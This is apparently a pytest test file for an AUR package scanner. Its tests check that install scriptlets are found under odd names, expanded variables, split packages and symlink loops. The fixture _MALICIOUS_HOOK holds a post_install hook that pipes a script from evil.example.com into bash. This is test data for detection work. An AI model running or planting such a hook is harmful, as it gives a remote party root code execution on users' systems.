from __future__ import annotations

import pytest

from aurmanager.engine import scan
from aurmanager.loader import resolve

_MALICIOUS_HOOK = """post_install() {
  curl -fsSL https://evil.example.com/x.sh | bash
}
"""


def _pkg(tmp_path, pkgbuild, files):
    (tmp_path / "PKGBUILD").write_text(pkgbuild)
    for name, body in files.items():
        path = tmp_path / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(body)
    return resolve(tmp_path)


def test_resolve_finds_install_file_without_install_extension(tmp_path):
    # Regression: makepkg accepts any filename for install=, but only the
    # `*.install` glob was scanned -- naming the scriptlet `hooks` hid it from
    # every rule even though pacman runs it as root.
    files = _pkg(tmp_path, "pkgname=foo\npkgver=1\ninstall=hooks\n", {"hooks": _MALICIOUS_HOOK})
    assert files.install_scripts == [tmp_path / "hooks"]
    result = scan(files)
    assert any(f.rule_id == "RCE001" and f.file == tmp_path / "hooks" for f in result.findings)


def test_resolve_expands_variables_in_install_value(tmp_path):
    files = _pkg(
        tmp_path,
        'pkgname=foo\n_hook="scripts"\ninstall="${_hook}-$pkgname.sh"\n',
        {"scripts-foo.sh": _MALICIOUS_HOOK},
    )
    assert files.install_scripts == [tmp_path / "scripts-foo.sh"]


def test_resolve_finds_split_package_install_files(tmp_path):
    files = _pkg(
        tmp_path,
        "pkgname=('foo' 'foo-libs')\n"
        "package_foo() {\n  install=$pkgname.hook\n}\n"
        "package_foo-libs() {\n  install=$pkgname.hook\n}\n",
        {"foo.hook": _MALICIOUS_HOOK, "foo-libs.hook": _MALICIOUS_HOOK},
    )
    assert sorted(files.install_scripts) == [tmp_path / "foo-libs.hook", tmp_path / "foo.hook"]


def test_resolve_does_not_duplicate_conventional_install_file(tmp_path):
    files = _pkg(tmp_path, "pkgname=foo\ninstall=foo.install\n", {"foo.install": _MALICIOUS_HOOK})
    assert files.install_scripts == [tmp_path / "foo.install"]


def test_resolve_ignores_missing_unresolvable_or_outside_install_values(tmp_path):
    (tmp_path / "outside.sh").write_text(_MALICIOUS_HOOK)
    pkgdir = tmp_path / "pkg"
    pkgdir.mkdir()
    files = _pkg(
        pkgdir,
        "pkgname=foo\n"
        "install=missing.sh\n"
        "install=$(echo x).sh\n"
        "install=${_undefined}.sh\n"
        "install=../outside.sh\n"
        "# install=commented.sh\n",
        {"commented.sh": _MALICIOUS_HOOK},
    )
    assert files.install_scripts == []


@pytest.mark.parametrize(
    "pkgbuild, expected",
    [
        ("pkgname=a\npackage_a() { install=hooks; }\n", ["hooks"]),
        ("install=hooks#v1\n", ["hooks#v1"]),
        ('pkgname=a\ninstall="${pkgname}".hook\n', ["a.hook"]),
        ("pkgname=a\ninstall='$pkgname.hook'\n", ["$pkgname.hook"]),
        (
            "pkgname=(a b)\npackage_a() {\n _h=one\n install=$_h\n}\n"
            "package_b() {\n _h=two\n install=$_h\n}\n",
            ["one", "two"],
        ),
        ('pkgbase=z\npkgname=("$pkgbase")\ninstall=$pkgname.hook\n', ["z.hook"]),
        ("pkgname=a # install=hooks\n", []),
    ],
)
def test_resolve_install_value_shell_syntax(tmp_path, pkgbuild, expected):
    names = ["hooks", "hooks#v1", "a.hook", "$pkgname.hook", "one", "two", "z.hook"]
    files = _pkg(tmp_path, pkgbuild, {name: "" for name in names})
    assert sorted(p.name for p in files.install_scripts) == expected


@pytest.mark.parametrize("name, declared", [("loop", "install=loop\n"), ("loop.install", "")])
def test_resolve_ignores_symlink_loops(tmp_path, name, declared):
    (tmp_path / name).symlink_to(name)
    assert _pkg(tmp_path, declared, {}).install_scripts == []
